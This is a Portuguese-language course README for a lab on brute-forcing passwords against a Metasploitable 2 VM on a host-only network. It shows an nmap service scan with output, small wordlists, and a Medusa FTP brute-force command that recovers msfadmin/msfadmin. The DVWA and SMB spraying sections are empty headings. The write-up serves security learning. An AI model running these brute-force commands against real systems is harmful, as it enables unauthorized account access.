# ataque-brute-force-medusa-kali
 Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux - Curso Dio: Santander - Cibersegurança do Zero a prática


##  Objetivo
Este repositório documenta testes práticos de força bruta e password spraying em serviços comuns (FTP, Formulário Web e SMB), com foco em entender como esses ataques acontecem e quais medidas de proteção evitam invasões.

##  Ambiente
Para a simulação do ataque, foi utilizado o **Kali Linux** e **Metasploitable 2** no VirtualBox, com **rede interna (host-only)**.

##  NMAP
Para iniciar os testes com o Medusa, eu mapeei os serviços ativos no alvo: <br>
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
Resultado: 
```text
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

Todas as portas (`21/tcp`, `22/tcp`, `80/tcp`, `139/tcp` e `445/tcp`) retornaram como `open`, confirmando os serviços que seriam testados nos cenários seguintes (FTP na 21, DVWA/HTTP na 80 e SMB nas 139/445).


### Cenários Executados
#### 1. Força Bruta em FTP:  
A primeira coisa que realizei foi a criação das wordlists simples:  
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Depois realizei a execução do ataque com Medusa:  
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

- `-h`: IP do alvo (Metasploitable 2 na rede Host-Only)
- `-U` / `-P`: listas de usuários e senhas
- `-M ftp`: módulo do serviço FTP
- `-t 6`: quantidade de tentativas simultâneas (threads)

Resultado:
O Medusa retornou `SUCCESS` para a credencial `msfadmin/msfadmin`
Em seguida, validei o acesso conectando manualmente com `ftp 192.168.56.101` e confirmando o login.


#### 2. Formulário web (DVWA):  

#### 3. Password spraying em SMB
